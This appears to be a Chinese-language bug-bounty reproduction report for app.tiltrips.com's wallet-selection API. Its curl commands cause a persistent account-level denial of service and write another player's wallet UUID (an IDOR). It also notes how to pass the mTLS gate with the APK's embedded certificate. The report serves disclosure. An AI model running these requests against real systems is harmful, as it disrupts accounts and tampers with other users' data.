# app.tiltrips.com /api/v1/player-wallet/select/ 偏好字段无校验 → 持久 500

## 前置条件

- 任意已登录玩家会话：Cookie `sessionid=...`、`csrftoken=...`，POST 需 `X-CSRFToken: <csrftoken>` + `Origin: https://app.tiltrips.com` + `Content-Type: application/json`
- 站点前置 mTLS：需 APK 内嵌客户端证书（`--cert client.crt --key client.key`）。也可用 `--resolve app.tiltrips.com:443:<CF边缘IP>` 锁边缘
- 本机有系统代理时必须 `--noproxy '*'`（或 requests `trust_env=False`），否则代理错误页会让判据失真

## 0) 基线：确认当前收银台可用（可选但推荐）

```bash
curl -sS --noproxy '*' -b jar -w '\n[%{http_code}]\n' \
  https://app.tiltrips.com/api/v1/cashier/data/
# 期望 200，body 里有本账号 wallets / balances
```

## 1) 写非法 wallet_id（整数）

```bash
curl -sS --noproxy '*' -b jar -X POST \
  'https://app.tiltrips.com/api/v1/player-wallet/select/' \
  -H 'Content-Type: application/json' \
  -H "X-CSRFToken: $CSRF" \
  -H 'Origin: https://app.tiltrips.com' \
  -d '{"wallet_id":32403234}'
```

判据：

```json
HTTP/1.1 200 OK
{"success": true, "selected_wallet": 32403234}
```

即服务端把整数原样存入偏好，无类型/存在性校验。

## 2) 确认持久化副作用（账号级 DoS）

```bash
curl -sS --noproxy '*' -b jar -w '\n[%{http_code}]\n' \
  https://app.tiltrips.com/api/v1/cashier/data/
# → HTTP 500 {"error": "Failed to fetch wallet data"}

curl -sS --noproxy '*' -b jar -o cur.html -w '%{http_code} %{size_download}\n' \
  https://app.tiltrips.com/api/v1/cashier/withdraw/currencies/
# → HTTP 500 品牌错误页（约 7KB），提现货币列表整体不可用
```

对照：写入另一个正常玩家的整数钱包 id（如 `16282`）同样 200 且 cashier/data 仍 500 ——
说明落库的是「当前选中货币钱包」偏好字段，而该字段被 cashier 侧按 UUID 解析，整数必然抛异常。

## 3) 写入他人钱包 UUID（写侧越权，读未坐实）

```bash
curl -sS --noproxy '*' -b jar -X POST \
  'https://app.tiltrips.com/api/v1/player-wallet/select/' \
  -H 'Content-Type: application/json' -H "X-CSRFToken: $CSRF" \
  -H 'Origin: https://app.tiltrips.com' \
  -d '{"wallet_id":"1c6c0879-83d8-58ed-a642-c20f59d6e283"}'
# → 200 {"success": true, "selected_wallet": "1c6c0879-..."}
```

注意：之后 `cashier/data` 仍只返回本账号钱包，**没有**证明跨账号读取或跨账号扣款。
可作为「归属校验缺失（write path IDOR）」的旁证，不要当成资金面越权写结论。

## 4) 恢复（必做）

```bash
# 本账号 USD 货币钱包的完整 UUID（从 0) 的 cashier/data 响应里取）
curl -sS --noproxy '*' -b jar -X POST \
  'https://app.tiltrips.com/api/v1/player-wallet/select/' \
  -H 'Content-Type: application/json' -H "X-CSRFToken: $CSRF" \
  -H 'Origin: https://app.tiltrips.com' \
  -d '{"wallet_id":"32403234-a17d-562b-bded-b4a0d26fb94a"}'
# → 200；随即 GET /api/v1/cashier/data/ 恢复 200
```

## 判据总结

| 观察 | 结论 |
|---|---|
| 任意类型/不存在/他人 wallet_id 均 200 + 原样回显 | 写入侧无类型、存在性、归属校验 |
| 写入后 cashier/data 与 cashier/withdraw/currencies 双 500 且持久 | 偏好被资金面强依赖，坏值 = 账号级持久 DoS |
| 写回正确货币钱包 UUID 后立即恢复 200 | 同一偏好字段，问题只在校验缺失 |
| cashier/data 不返回他人钱包 | 跨账号读取未坐实，勿夸大 |

## 失败排查

- **403 / CSRF 错误**：`X-CSRFToken` 必须等于 `csrftoken` cookie 值，且带 `Origin`；会话过期需重新登录
- **401**：sessionid 无效（mTLS 前置站点还常见证书链缺失导致 400/403）
- **一直 500 但第一步没成功**：该账号偏好此前已被写坏，直接跳到「恢复」步骤赎回到正确 UUID 再测
- **写回正确 UUID 仍 500**：取错钱包层级——要用「货币钱包」UUID，不是玩家钱包 id，也不是别的币种钱包 UUID
- **代理 502/5xx 页面**：本机代理污染，改 `--noproxy '*'` 直连
